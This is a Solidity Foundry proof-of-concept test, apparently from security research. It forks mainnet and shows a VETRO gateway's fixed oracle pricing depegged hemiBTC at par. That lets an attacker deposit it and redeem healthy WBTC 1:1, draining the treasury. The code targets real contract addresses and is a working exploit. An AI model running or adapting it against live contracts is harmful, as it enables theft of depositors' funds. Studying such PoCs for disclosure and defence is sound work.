// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.30;

import { Test, console2 } from "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}

interface IGateway {
    function deposit(address tokenIn, uint256 amountIn, uint256 minPeggedOut, address receiver) external returns (uint256);
    function redeem(address tokenOut, uint256 peggedIn, uint256 minOut, address receiver) external returns (uint256);
    function requestRedeem(uint256 peggedAmount) external;
    function previewDeposit(address, uint256) external view returns (uint256);
    function previewRedeem(address, uint256) external view returns (uint256);
    function maxMint() external view returns (uint256);
    function withdrawalDelay() external view returns (uint256);
}

interface ITreasury {
    function withdrawable(address) external view returns (uint256);
}

contract VetroFixedOracle is Test {
    IGateway constant GATEWAY = IGateway(0xCBA2Ffa0AC52d7871a4221a871793Eb788013faB);
    ITreasury constant TREASURY = ITreasury(0xd25a7b0b817fD816d0995eC67fb70e75EE65Bd7F);
    IERC20 constant VETBTC = IERC20(0xf196C68233464A16CFDa319a47c21f4cECa62001);
    IERC20 constant WBTC = IERC20(0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599);
    IERC20 constant HEMIBTC = IERC20(0x06ea695B91700071B161A434fED42D1DcbAD9f00);

    address attacker;

    // Pinned to the block range where this finding was confirmed live (TVL check 2026-10-23,
    // ~$906K; see portfolio redaction policy note). Current live reserves have since moved;
    // this block preserves the on-chain evidence as of discovery, per standard PoC practice.
    uint256 constant PIN_BLOCK = 26254895;

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_RPC_URL"), PIN_BLOCK);
        attacker = makeAddr("attacker");
        assertEq(WBTC.decimals(), 8, "wbtc dec");
        assertEq(HEMIBTC.decimals(), 8, "hemi dec");
        assertEq(VETBTC.decimals(), 18, "vetbtc dec");
        assertTrue(GATEWAY.withdrawalDelay() > 0, "no delay");
    }

    // Depeg drain: attacker acquires hemiBTC cheaply during a depeg (modeled by deal, since the
    // fork cannot force a real market depeg). VETRO's oracle still reports hemiBTC = 1.0, so it is
    // deposited at forced par and the healthy WBTC reserve is redeemed 1:1 and drained.
    function test_depegDrainsHealthyWbtcReserve() public {
        uint256 amtHemi = 2e7; // 0.2 hemiBTC, under the ~0.242 WBTC treasury cap
        deal(address(HEMIBTC), attacker, amtHemi);

        uint256 treasuryWbtcBefore = TREASURY.withdrawable(address(WBTC));
        uint256 attackerWbtcBefore = WBTC.balanceOf(attacker);
        console2.log("gasLeft: start", gasleft());

        vm.startPrank(attacker);
        HEMIBTC.approve(address(GATEWAY), amtHemi);
        uint256 minted = GATEWAY.deposit(address(HEMIBTC), amtHemi, 0, attacker);
        console2.log("vetBTC minted from depegged hemiBTC (1e18)", minted);

        VETBTC.approve(address(GATEWAY), minted);
        GATEWAY.requestRedeem(minted);
        console2.log("gasLeft: pre-warp", gasleft());
        vm.warp(block.timestamp + GATEWAY.withdrawalDelay() + 1);

        uint256 wbtcOut = GATEWAY.redeem(address(WBTC), minted, 0, attacker);
        console2.log("gasLeft: post-redeem", gasleft());
        vm.stopPrank();

        uint256 attackerWbtcAfter = WBTC.balanceOf(attacker);
        uint256 treasuryWbtcAfter = TREASURY.withdrawable(address(WBTC));
        console2.log("healthy WBTC extracted (1e8)", wbtcOut);
        console2.log("treasury WBTC before (1e8)", treasuryWbtcBefore);
        console2.log("treasury WBTC after  (1e8)", treasuryWbtcAfter);

        assertGt(attackerWbtcAfter, attackerWbtcBefore, "no wbtc drained");
        assertLt(treasuryWbtcAfter, treasuryWbtcBefore, "treasury not drained");
    }
}
